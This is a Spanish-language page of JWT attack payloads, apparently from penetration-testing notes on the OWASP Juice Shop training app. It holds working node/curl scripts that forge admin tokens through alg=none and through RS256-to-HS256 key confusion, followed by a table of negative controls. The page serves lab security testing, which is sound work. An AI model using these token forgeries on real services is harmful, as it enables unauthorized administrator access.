# Payloads — jwt-analysis

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/05-jwt-none.md`.
> El resto de payloads de esta página no se ha ejecutado.

## Decodificar
```bash
node -e 'const [h,p]=process.argv[1].split(".");for(const x of [h,p])console.log(Buffer.from(x,"base64url").toString())' "$TOKEN"
```

## 1. alg=none
```bash
BASE=http://localhost:3000
TOK=$(node -e '
const b=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
console.log(b({alg:"none",typ:"JWT"})+"."+b({status:"success",data:{id:1,email:"jwtn3d@juice-sh.op",role:"admin"},iat:Math.floor(Date.now()/1000)})+".")')
curl -s "$BASE/api/Users" -H "Authorization: Bearer $TOK" | jq '.data | length'
```
Variantes: `None`, `NONE`, `nOnE`; con y sin el punto final.

## 2. Confusión RS256 → HS256
La clave pública, byte a byte, se usa como secreto HMAC.
```bash
curl -s "$BASE/encryptionkeys/jwt.pub" -o recon/jwt.pub
TOK=$(node -e '
const c=require("crypto"),k=require("fs").readFileSync("recon/jwt.pub");
const b=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
const s=b({alg:"HS256",typ:"JWT"})+"."+b({status:"success",data:{id:1,email:"rsa_lord@juice-sh.op",role:"admin"},iat:Math.floor(Date.now()/1000)});
console.log(s+"."+c.createHmac("sha256",k).update(s).digest("base64url"))')
curl -s "$BASE/api/Users" -H "Authorization: Bearer $TOK" | jq '.data | length'
```

## 3. Controles negativos (obligatorios)
| Prueba | Esperado si verifica bien |
|---|---|
| Token legítimo con un carácter de la firma cambiado | 401 |
| Claim `role` cambiado, firma original | 401 |
| Sin token | 401 |

Si el control también da 200, el endpoint es público y no hay bypass de JWT.

Primitivas: `primitives/by-class/jwt-attack/`.
